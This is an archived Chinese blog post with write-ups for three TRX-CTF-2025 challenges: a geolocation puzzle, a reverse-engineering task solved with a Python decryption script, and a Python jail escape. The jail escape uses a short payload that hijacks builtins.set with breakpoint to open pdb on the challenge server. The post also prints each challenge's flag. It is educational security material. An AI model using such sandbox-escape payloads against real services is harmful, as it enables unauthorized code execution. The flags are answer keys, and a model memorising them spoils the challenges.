---
title: TRX-CTF-2025 WriteUp
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2025/11/14/trx-ctf-2025-writeup
published_at: '2025-11-14'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: TRX-CTF-2025 WriteUp Er Titus 你能找到提托在某次冒…
license: 版权归原作者所有
content_hash: sha256:11ea1c4eadccd1150df86958da7d09cbf0df72b72b75f796f563e746ed149127
---

> **原文标题**：TRX-CTF-2025 WriteUp
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2025/11/14/trx-ctf-2025-writeup>
> **发布日期**：2025-11-14 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

2025年11月14日2025年11月14日[CTF WriteUp](https://grrchmy.cn/category/ctf-writeup/)

# [TRX-CTF-2025](https://github.com/TheRomanXpl0it/TRX-CTF-2025/tree/main) WriteUp

# Er Titus

```txt
你能找到提托在某次冒险中的位置吗？

该标记是地点名称，空格替换为'_'，字母仅限小写ASCII字符（如遇到'è'等字符则替换为'e'），最后整体包裹在TRX{}中（示例："Naples International Airport"对应"TRX{naples_international_airport}"）
```

![img](./images/01.webp)

谷歌搜图确认是**Lyon-Saint Exupéry Airport**

flag就是：

```txt
TRX{lyon_saint_exupery_airport}
```

# Perfect Bird(Rev)

```txt
如展翅翱翔的飞鸟，你追寻完美的语言，而后……你遇见了这般文字。
```

附件chall.db3后缀用SQLiteStudio打开提示不是数据库文件`flie is not a SQL database`。

010Editor 打开文件，能直接得到字符串，截取其中的一部分：

```txt
if (;;;;;;;;;;;;;;;;;;;;42) {
const var v = m[a-1]!!!!!!!!
      const var w = ((42 ^ v) % 256) ^ 0xfd!
m[a-1] = w!!!!!!!!!
const var a<-3> = 42 % 39!
      42 += 1!!!!!!!!!!
   }
```

删除不必要的符号：

i取代变量42,这个语言的索引是从-1开始的

```txt
 if (i) {
 v = m[a-1]
      const var w = ((i ^ v) % 256) ^ 0xc7
      m[a-1] = w
      a=i % 39
      i+= 1
   }
```

原加密逻辑就是：

```txt
#if (i) {
#v = m[a-1]
# w = ((42 ^ v) % 256) ^ 0x75
#m[a-1] = w
```

在解决这道题的过程中学了一点新东西，一个数学概念**对合**：

```txt
对合(involution)或对合函数，是自己的逆函数的函数，就是说f(f(x)) = x 对于所有 f 的定义域中的 x。
```

所以只要再次对m进行加密，就能得到flag。

加密脚本如下：

```python
file = "chall.txt"
with open(file,"r") as f :
    #换行来进行列表
    code = f.read().split("\n")
    #去除！然后让code 变成一个列表
    code = [c.strip().replace('!',' ') for c in code ]
    #print(code)
m= [205, 242, 231, 208, 235, 150, 5, 14, 162, 115,
             134, 81, 118, 138, 49, 16, 54, 142, 80, 102,
             139, 35, 127, 83, 52, 106, 200, 185, 153, 203,
             34, 66, 62, 12, 7, 166, 34, 81, 250]
#下面的内容是再次进行加密
start_words= 'const var w = '
key = [c[len(start_words):] for c in code if c.startswith(start_words)] #列表表达式
for i,num in enumerate(key):
    key_num = int(num.split("^")[2],16) #转化为10进制
    addr = i % len(m)  # a = i% 39
    m[addr] = ((i ^ m[addr]) % 256) ^ key_num
flag = bytes(m).decode()
print(flag)
#原加密逻辑：
#if (i) {
#v = m[a-1]
# w = ((42 ^ v) % 256) ^ 0x75
#m[a-1] = w
   #}
```

所以最后的flag就是：

```txt
TRX{tHi5_I5_th3_P3rf3ct_l4nGU4g3!!!!!!}
```

# Golf

“`plain txt
“我们去打高尔夫吧”
DJ Khaled
nc golf.ctf.theromanxpl0.it 7000

````
查看附件的逻辑：

```python
#!/usr/bin/env python3.13
if(c:=input()).isascii()*~-any(x in(c)for(x)in'!"#\'()*+-:<>@[]\\_{}'):exec(c[:43])
````

1.要求输入匹配ASCII标里的内容

2.不允许使用‘!”#\'()*+-:<>@[]\_{}’符号

3.限制输入的代码长度为43个字符即c[:43]

**分析：**

exec()是一个非常牛逼的函数，类似于eval()，我们输入的c会被exec()执行，但是Imort语句还在，而且我们可以用的字符串是：

```txt
?.,|^/`;=&~$%
```

构建一个payloda来绕过限制，这个paylaod包含的函数不需要传入参数（因为”()”已经被禁用），在python中存在一个工具`pdb`,搭配`brekpoint`()函数句使用，下面是例子：

```python
def my_function(x, y):
    z = x + y
    breakpoint()  # 在这里设置断点
    return z

# 调用函数
result = my_function(3, 4)
```

运行得到：

```powershell
D:\Python\python.exe C:\Users\Tian\PyCharmMiscProject\TRXCTF2025\Golf\brakpoint的使用.py
> c:\users\tian\pycharmmiscproject\trxctf2025\golf\brakpoint的使用.py(4)my_function()
-> return z
(Pdb)
```

当程序执行到这个位置时（即出现 breakpoint()的位置），它将暂停，并打开一个交互式调试器（pdb）。在调试器中，你可以查看变量的值，执行代码，甚至修改代码

查看官方的WP，思路就是找到一个paylaod,使得pdb被启动,在pdb里面读取flag的信息。

我们可在Python内部寻找异常触发机制——当异常发生时会被激活的特殊指令

最可控的就是映入没有定义的变量：

```python
>>> x
Traceback (most recent call last):
  File "<python-input-5>", line 1, in <module>
    x
NameError: name 'x' is not defined
```

现在我们可以尝试覆盖某些内置函数，看看它们是否在抛出异常前被调用。我们的目标是找到一个不带参数的函数，以便用`breakpoint`覆盖它。`set`是一个不错的候选对象。让我们尝试覆盖它：

```py
import builtins;builtins.set = breakpoint;a

# Output:
  File "/slop.py", line 1, in <module>
    import builtins;builtins.set = breakpoint;a
NameError: name 'a' is not defined
```

这个 Payload 并没有像预期的那样直接给出 pdb 的交互式 Shell。虽然 breakpoint 确实被调用了，但程序还是退出了。

breakpoint() 函数在**第一次被调用**时，它需要先 import pdb 模块以及 pdb 所需的其他依赖。而 pdb 模块在导入过程中，**它自己可能就会用到 set 函数**

这就产生了一个时序问题：

1. 我们触发 NameError。
2. 异常处理机制准备调用 set (此时它已经被我们换成了 breakpoint)。
3. breakpoint 首次执行，开始 import pdb。
4. pdb 在导入时，调用了 set。但此时 set 已经被我们换成了 breakpoint，导致了意外的递归或错误，使得劫持失败。

所以最后的解决办法就是：

**在我们劫持** **set** **之前，手动先把** **pdb** **模块导入好。**

## 最终有效载荷

```py
import pdb,builtins;builtins.set = breakpoint;a
```

该有效负载仍然过长，因此我们需要缩短它：

```py
import pdb,builtins as e;e.set=breakpoint;a
```

这成功地突破了监狱，使我们能够拿到flag。

**对payload的解释**：

import builtins: 导入 builtins 模块，这个模块掌管着所有 Python 的内置函数，如 print, len, set 等。

builtins.set = breakpoint: **这是最关键的劫持步骤**。它把全局的 set 函数替换成了 breakpoint 函数。从此以后，任何代码尝试调用 set，实际上执行的都是 breakpoint。

a: 这是我们的“雷管”，触发 NameError

由于无法构建镜像，目前还不能复现。但是思路就是这样，关键在于pdb和覆盖掉set函数。

[TRX-CTF-2025 WriteUp](https://grrchmy.cn/2025/11/14/trx-ctf-2025-writeup/)
<https://grrchmy.cn/2025/11/14/trx-ctf-2025-writeup/>

作者
:   清屿

发布于
:   2025年11月14日

更新于
:   2025年11月14日

许可协议
:   [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

署名-非商业性使用-相同方式共享 4.0 国际

[#TRXCTF](https://grrchmy.cn/tag/trxctf/)
